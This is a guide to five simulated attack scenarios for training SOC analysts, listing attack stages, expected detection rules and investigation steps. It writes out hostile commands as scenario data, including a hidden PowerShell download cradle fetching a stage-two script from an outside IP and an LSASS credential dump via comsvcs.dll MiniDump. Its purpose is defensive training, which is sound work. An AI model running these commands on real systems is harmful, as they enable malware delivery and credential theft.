# AttackTrace — SOC Replay Lab Scenarios Guide

The SOC Replay Lab includes 5 pre-packaged, multi-stage cyber attack scenarios. Each scenario is designed to replicate realistic adversary tactics and provide actionable training for SOC analysts.

---

### Scenario 1: External Brute Force to Account Compromise
- **Scenario ID:** `SCENARIO-01`
- **Difficulty:** Entry-Level
- **Target User:** `finance_admin`
- **Host:** `WKSTN-FIN-01`
- **Attacker IP:** `185.220.101.45`
- **Stages:**
  1. *Password Spray & Brute Force:* 5 failed logons (Event 4625) within a 10-minute window.
  2. *Interactive Logon:* Successful authentication (Event 4624 Type 10) from the identical IP.
  3. *Reconnaissance:* Execution of `whoami.exe /all` and `net.exe group "Domain Admins" /domain`.
- **Expected Findings:** `RULE-AUTH-001` and `RULE-AUTH-002` trigger; High Severity incident created.
- **Investigation Steps:** Check MFA status in Entra ID signin logs; revoke active sessions; quarantine workstation.

---

### Scenario 2: Spearphishing Attachment to PowerShell Cradle
- **Scenario ID:** `SCENARIO-02`
- **Difficulty:** Intermediate
- **Target User:** `sarah.connor`
- **Host:** `WKSTN-ENG-08`
- **Staging C2:** `45.33.32.156:8080`
- **Stages:**
  1. *Weaponized Macro:* `WINWORD.EXE` spawns `powershell.exe -w hidden -enc ...`.
  2. *Web Cradle:* PowerShell executes `Net.WebClient.DownloadString('http://45.33.32.156:8080/stage2.ps1')`.
- **Expected Findings:** `RULE-PROC-002` (Office Child Process) and `RULE-PROC-001` (Web Cradle) trigger.
- **Investigation Steps:** Isolate `WKSTN-ENG-08`; review email gateway for other recipients of the attachment; deploy ASR rule.

---

### Scenario 3: Credential Dumping via LSASS Memory Access
- **Scenario ID:** `SCENARIO-03`
- **Difficulty:** Intermediate
- **Target User:** `m.scott`
- **Host:** `WKSTN-ACC-03`
- **Stages:**
  1. *Privilege Verification:* Attacker verifies `SeDebugPrivilege` via `whoami /priv`.
  2. *LSASS Handle Access:* `rundll32.exe comsvcs.dll, MiniDump` requests access mask `0x1010` on `lsass.exe`.
- **Expected Findings:** `RULE-CRED-001` triggers (Critical Severity).
- **Investigation Steps:** Immediately isolate endpoint; identify all accounts logged on within the last 48 hours; force enterprise password resets; enable Windows Defender Credential Guard.

---

### Scenario 4: High-Volume Data Exfiltration Spike
- **Scenario ID:** `SCENARIO-04`
- **Difficulty:** Intermediate
- **Target User:** `david.wallace`
- **Host:** `WKSTN-EXEC-02`
- **Destination IP:** `198.51.100.89:4444`
- **Stages:**
  1. *Data Staging:* `7za.exe` compresses confidential folder into `%TEMP%\exfil_staged.7z`.
  2. *Network Egress:* NetFlow records show 89MB outbound TCP transfer to port 4444.
- **Expected Findings:** `RULE-EXFIL-001` and `RULE-NET-001` trigger.
- **Investigation Steps:** Deploy perimeter firewall IP block for `198.51.100.89`; terminate network connection; assess classification of exfiltrated data.

---

### Scenario 5: Full Multi-Stage Cyber Kill Chain
- **Scenario ID:** `SCENARIO-05`
- **Difficulty:** Advanced
- **Target User:** `jdoe`
- **Host:** `WKSTN-FIN-04`
- **Attacker IP:** `185.220.101.45`
- **Stages:**
  1. *External Initial Access:* Brute force into `jdoe` from `185.220.101.45`.
  2. *Endpoint Staging:* Word attachment executes in-memory PowerShell cradle.
  3. *Privilege Escalation:* Account `jdoe` added to `Domain Admins` (Event 4728).
  4. *Credential Harvesting:* Memory read handle against `lsass.exe`.
  5. *C2 & Exfiltration:* Outbound TCP beaconing and 77MB data transfer to port 4444.
- **Expected Findings:** Correlates 5 distinct alerts across 5 MITRE tactics into a unified **Critical Incident (`INC-2026-001`, Risk Score: 95/100)** with chronological attack story and explicit Telemetry Gap notifications.
